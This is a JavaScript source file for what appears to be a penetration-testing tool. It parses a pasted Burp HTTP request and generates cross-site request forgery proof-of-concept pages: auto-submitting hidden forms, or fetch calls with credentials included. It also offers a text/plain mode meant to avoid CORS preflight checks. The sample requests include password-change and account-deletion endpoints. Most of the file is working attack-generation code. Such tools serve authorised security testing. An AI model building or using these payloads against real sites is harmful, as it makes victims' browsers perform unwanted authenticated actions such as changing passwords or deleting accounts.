"use strict";
/* ============ CSRF parser ============ */
const FORBIDDEN=["host","cookie","content-length","connection","origin","referer","accept-encoding","user-agent","content-type"];
let parsed=null;

function parseMultipart(body,boundary){
  const parts=[],needle="--"+boundary;
  body.split(needle).forEach(seg=>{
    if(!seg||seg==="--"||seg==="--\r\n"||seg.startsWith("--"))return;
    const s=seg.replace(/^\r\n/,"").replace(/\n$/,"");
    const splitAt=s.indexOf("\r\n\r\n")>=0?s.indexOf("\r\n\r\n"):s.indexOf("\n\n");
    if(splitAt<0)return;
    const head=s.slice(0,splitAt),val=s.slice(splitAt+(s.slice(splitAt,splitAt+2)==="\r\n"?4:2)).replace(/\r\n$/,"");
    const disp=(head.match(/content-disposition:[^\r\n]*/i)||[""])[0];
    const name=(disp.match(/name="([^"]*)"/)||[])[1]||"(unnamed)";
    const filename=(disp.match(/filename="([^"]*)"/)||[])[1];
    const ct=(head.match(/content-type:\s*([^\r\n]*)/i)||[])[1]||"";
    parts.push({name,value:filename?"":val,file:!!filename,filename:filename||"",contentType:ct.trim()});
  });
  return parts;
}

function parseRequest(raw){
  raw=raw.replace(/\r\n/g,"\n").replace(/\r/g,"\n");
  const sep=raw.indexOf("\n\n");
  const head=sep>=0?raw.slice(0,sep):raw;
  const body=sep>=0?raw.slice(sep+2):"";
  const lines=head.split("\n").filter(l=>l.trim()!=="");
  if(!lines.length)throw new Error("Empty input — paste a Burp request first.");
  const reqLine=lines[0].trim().split(/\s+/);
  let method=(reqLine[0]||"GET").toUpperCase();
  let target=reqLine[1]||"/";
  const headers=[];
  for(let i=1;i<lines.length;i++){
    const m=lines[i].match(/^([^:]+):\s*(.*)$/);
    if(m)headers.push({name:m[1].trim(),value:m[2].trim()});
  }
  const getH=n=>{const h=headers.find(h=>h.name.toLowerCase()===n);return h?h.value:"";};
  if(getH(":method"))method=getH(":method").toUpperCase();
  if(getH(":path"))target=getH(":path");
  let host=getH(":authority")||getH("host");
  let pathQ=target,queryFields=[];
  if(/^https?:\/\//i.test(target)){
    try{const u=new URL(target);host=host||u.host;pathQ=u.pathname+u.search;}catch(e){}
  }
  const qIdx=pathQ.indexOf("?");
  if(qIdx>=0){
    queryFields=[...new URLSearchParams(pathQ.slice(qIdx+1)).entries()].map(([name,value])=>({name,value}));
    pathQ=pathQ.slice(0,qIdx);
  }
  const ctRaw=getH("content-type")||"";
  const ct=ctRaw.toLowerCase();
  const trimmed=body.trim();
  let bodyType="none",fields=[],jsonText="",rawBody=body,warnings=[];
  if(trimmed!==""){
    if(ct.includes("multipart/form-data")){
      bodyType="multipart";
      const b=(ctRaw.match(/boundary="?([^";]+)"?/i)||[])[1]||"";
      fields=parseMultipart(body,b);
      if(fields.some(f=>f.file))warnings.push("Multipart contains file field(s): browsers cannot preset file inputs in a PoC — they are sent empty, and a real file upload needs the victim's own file.");
    }else if(ct.includes("json")||/^\s*[[{]/.test(body)){
      bodyType="json";jsonText=body;
      try{const o=JSON.parse(body);jsonText=JSON.stringify(o,null,2);}catch(e){warnings.push("Body looks like JSON but failed to parse — it will be sent verbatim.");}
    }else if(ct.includes("x-www-form-urlencoded")||(/^[^\s&]+=[^&\s]*(&[^\s&]+=[^&\s]*)*$/.test(trimmed))){
      bodyType="urlencoded";
      fields=[...new URLSearchParams(body).entries()].map(([name,value])=>({name,value}));
    }else if(ct.includes("xml")||/^\s*</.test(body)){bodyType="xml";}
    else{bodyType="raw";}
  }
  const scheme=(getH("origin")||getH("referer")).match(/^https?:/)||[];
  if(scheme.length)$("#schemeSel").value=scheme[0].replace(":","");
  const stripped=headers.filter(h=>FORBIDDEN.includes(h.name.toLowerCase())).map(h=>h.name);
  return{method,host,path:pathQ,urlPath:pathQ+(queryFields.length?"?"+qs(queryFields):""),
    headers,stripped,contentType:getH("content-type"),bodyType,fields,queryFields,jsonText,rawBody,body,warnings};
}

function buildUrl(){
  const scheme=$("#schemeSel").value;
  return scheme+"://"+parsed.host+parsed.path;
}

function currentFields(){
  return [...document.querySelectorAll(".field-value")].map((inp,i)=>{
    const row=inp.closest("tr");
    return{name:row.querySelector(".field-name").textContent,value:inp.value,file:row.querySelector(".file-badge")!==null};
  });
}
function currentJsonText(){
  const t=$("#jsonEditor");return t?t.value:parsed.jsonText;
}
function currentRaw(){
  const t=$("#rawEditor");return t?t.value:parsed.rawBody;
}

function renderParsed(){
  const p=parsed;
  const rows=[
    ["Method",'<span class="pill">'+esc(p.method)+"</span>"],
    ["URL",esc($("#schemeSel").value)+"://"+esc(p.host)+esc(p.path)+(p.queryFields.length?"?"+esc(qs(p.queryFields)):"")],
    ["Content-Type",esc(p.contentType||"(none)")],
    ["Body format",esc(p.bodyType)],
    ["Body fields",p.bodyType==="json"?"(edit JSON below)":String(p.fields.length)],
    ["Stripped headers",p.stripped.length?esc(p.stripped.join(", ")):"(none)"]
  ];
  $("#parsedInfo").innerHTML="<table>"+rows.map(r=>"<tr><td>"+r[0]+"</td><td>"+r[1]+"</td></tr>").join("")+"</table>";
  const ed=$("#editorArea");ed.innerHTML="";
  if(p.bodyType==="json"){
    ed.innerHTML="<p class='mini' style='margin:12px 0 6px'>Edit JSON body:</p><textarea id='jsonEditor' spellcheck='false'>"+esc(p.jsonText)+"</textarea>";
  }else if(p.bodyType==="urlencoded"||p.bodyType==="multipart"||(p.method==="GET"&&p.fields.length===0&&p.queryFields.length)){
    const list=p.fields.length?p.fields:p.queryFields;
    ed.innerHTML="<p class='mini' style='margin:12px 0 6px'>Fields (editable):</p><table><thead><tr><th style='width:42%'>Name</th><th>Value</th></tr></thead><tbody>"+
      list.map(f=>"<tr><td><span class='field-name'>"+esc(f.name)+"</span>"+(f.file?"<span class='badge file-badge'>file: "+esc(f.filename||"empty")+"</span>":"")+"</td><td><input type='text' class='field-value' value='"+esc(f.value)+"'></td></tr>").join("")+"</tbody></table>";
  }else if(p.bodyType==="xml"||p.bodyType==="raw"){
    ed.innerHTML="<p class='mini' style='margin:12px 0 6px'>Raw body (verbatim):</p><textarea id='rawEditor' spellcheck='false'>"+esc(p.rawBody)+"</textarea>";
  }else{
    ed.innerHTML="<p class='empty-note'>No request body.</p>";
  }
  $("#warnings").innerHTML=p.warnings.map(w=>"<p class='warn'>⚠ "+esc(w)+"</p>").join("");
  $("#generateBtn").disabled=false;
}

function doParse(){
  try{
    parsed=parseRequest($("#rawInput").value);
    renderParsed();
  }catch(e){
    $("#parsedInfo").innerHTML="<p class='warn'>⚠ "+esc(e.message)+"</p>";
    $("#generateBtn").disabled=true;
  }
}
$("#parseBtn").addEventListener("click",doParse);
$("#schemeSel").addEventListener("change",()=>{if(parsed)renderParsed();});

/* ============ samples ============ */
const SAMPLES={
json:`POST /api/v1/profile/update HTTP/2
Host: example.com
Content-Type: application/json
Origin: https://example.com
Cookie: session=REDACTED

{"name":"csrf-test","email":"victim@example.com","admin":false}`,
form:`POST /login/change-password HTTP/2
Host: example.com
Content-Type: application/x-www-form-urlencoded
Cookie: session=REDACTED

current=hunter2&new=pwned123&confirm=pwned123`,
multipart:`POST /api/avatar HTTP/2
Host: example.com
Content-Type: multipart/form-data; boundary=----WebKitFormBoundary7MA4YWxkTrZu0gW
Cookie: session=REDACTED

------WebKitFormBoundary7MA4YWxkTrZu0gW
Content-Disposition: form-data; name="display_name"

csrf-test
------WebKitFormBoundary7MA4YWxkTrZu0gW--`,
get:`GET /account/delete?confirm=yes&id=42 HTTP/2
Host: example.com
Cookie: session=REDACTED`
};
document.querySelectorAll(".sample-btn").forEach(b=>b.addEventListener("click",()=>{
  $("#rawInput").value=SAMPLES[b.dataset.sample];doParse();
}));

/* ============ generators ============ */
function escAttr(s){return String(s).replace(/&/g,"&amp;").replace(/</g,"&lt;").replace(/>/g,"&gt;").replace(/"/g,"&quot;");}
function resolveMode(){
  const sel=document.querySelector('input[name="mode"]:checked').value;
  if(sel!=="auto")return sel;
  if(!["GET","POST"].includes(parsed.method))return "fetch";
  if(parsed.bodyType==="json")return "textplain";
  if(parsed.bodyType==="urlencoded"||parsed.bodyType==="multipart"||parsed.bodyType==="none")return "form";
  return "fetch";
}
function jsonBodyLiteral(){
  const t=currentJsonText().trim();
  JSON.parse(t); /* validate, throws on bad JSON */
  return "("+t+")";
}
function genFetch(mode){
  const url=buildUrl()+(parsed.queryFields.length&&parsed.method!=="GET"?"?"+qs(parsed.queryFields):"");
  let bodyLine="",ctLine="",notes=[];
  const isTP=mode==="textplain";
  if(parsed.bodyType==="json"){
    ctLine='headers: {"Content-Type": "'+(isTP?"text/plain":(parsed.contentType||"application/json"))+'"},';
    bodyLine="body: JSON.stringify("+jsonBodyLiteral()+"),";
    if(!isTP)notes.push("Exact application/json may trigger a CORS preflight — the text/plain mode usually works better against real servers.");
  }else if(parsed.bodyType==="urlencoded"){
    const entries=currentFields().map(f=>[f.name,f.value]);
    if(isTP){ctLine='headers: {"Content-Type": "text/plain"},';bodyLine="body: "+jsStr(new URLSearchParams(entries).toString())+",";}
    else{ctLine='headers: {"Content-Type": "application/x-www-form-urlencoded"},';bodyLine="body: new URLSearchParams("+JSON.stringify(entries)+"),";}
  }else if(parsed.bodyType==="multipart"){
    const fields=currentFields();
    bodyLine="body: (()=>{const fd=new FormData();"+fields.map(f=>"fd.append("+jsStr(f.name)+","+jsStr(f.value)+");").join("")+"return fd;})(),";
    ctLine=""; /* browser sets multipart boundary automatically */
    if(fields.some(f=>f.file))notes.push("File field(s) are sent as empty text — browsers cannot preset file inputs.");
  }else if(parsed.bodyType==="xml"||parsed.bodyType==="raw"){
    ctLine='headers: {"Content-Type": "'+(isTP?"text/plain":(parsed.contentType||"text/plain"))+'"},';
    bodyLine="body: "+jsStr(currentRaw())+",";
  }
  const lines=["<script>","fetch("+jsStr(url)+", {",'  method: '+jsStr(parsed.method)+",",'  credentials: "include",'];
  if(ctLine)lines.push("  "+ctLine);
  if(bodyLine)lines.push("  "+bodyLine);
  lines.push("});","</scr"+"ipt>");
  return{code:lines.join("\n"),notes};
}
function genForm(){
  const isGet=parsed.method==="GET";
  const methodAttr=isGet?"get":"post";
  let enctype="application/x-www-form-urlencoded";
  if(parsed.bodyType==="multipart")enctype="multipart/form-data";
  const fields=isGet&&parsed.fields.length===0?parsed.queryFields:currentFields();
  const inputs=fields.map(f=>'<input type="hidden" name="'+escAttr(f.name)+'" value="'+escAttr(f.value)+'">').join("\n  ");
  const action=buildUrl()+(parsed.queryFields.length&&!isGet?"?"+qs(parsed.queryFields):"");
  const auto=$("#autoSubmit").checked;
  const code=[
    '<form id="csrf" method="'+methodAttr+'" action="'+escAttr(action)+'" enctype="'+enctype+'">',
    "  "+inputs,
    '  <input type="submit" value="Submit request">',
    "</form>",
    "<scr"+"ipt>"+(auto?"document.getElementById('csrf').submit();":"")+"</scr"+"ipt>"
  ].join("\n");
  const notes=[];
  if(!isGet&&!["POST"].includes(parsed.method))notes.push("HTML forms only send GET/POST — this PoC sends POST; use Fetch mode to preserve the "+parsed.method+" verb exactly.");
  if(fields.some(f=>f.file))notes.push("File field(s) are sent as empty text inputs — browsers cannot preset file inputs.");
  return{code,notes};
}
function generate(){
  if(!parsed)return;
  const mode=resolveMode();
  let result,notes=[];
  try{
    if(mode==="form"&&(parsed.bodyType==="urlencoded"||parsed.bodyType==="multipart"||parsed.bodyType==="none"||parsed.method==="GET")){
      result=genForm();
    }else if(mode==="form"){
      notes.push("HTML Form mode cannot faithfully reproduce a "+parsed.bodyType+" body, so a Fetch PoC was generated instead.");
      result=genFetch("fetch");
    }else{
      result=genFetch(mode);
      if(mode==="textplain"&&parsed.bodyType==="json")notes.push("Sends the JSON as text/plain (a simple request, no preflight). Works when the server parses the body regardless of Content-Type — verify against the target.");
    }
  }catch(e){
    $("#output").textContent="// Generation failed: "+e.message;
    $("#genWarn").style.display="block";
    $("#genWarn").textContent="⚠ "+e.message;
    $("#downloadBtn").disabled=true;return;
  }
  notes=notes.concat(result.notes||[]);
  $("#output").textContent=result.code;
  const gw=$("#genWarn");
  if(notes.length){gw.style.display="block";gw.textContent="⚠ "+notes.join(" ");}
  else gw.style.display="none";
  $("#downloadBtn").disabled=false;
  $("#copyBtn").disabled=false;
}
$("#generateBtn").addEventListener("click",generate);
$("#downloadBtn").addEventListener("click",()=>{
  const blob=new Blob([$("#output").textContent],{type:"text/html"});
  const a=document.createElement("a");a.href=URL.createObjectURL(blob);a.download="csrf-poc.html";a.click();URL.revokeObjectURL(a.href);
});
$("#copyBtn").addEventListener("click",async()=>{
  await navigator.clipboard.writeText($("#output").textContent);
  $("#copyBtn").textContent="Copied ✓";setTimeout(()=>$("#copyBtn").textContent="Copy",1500);
});
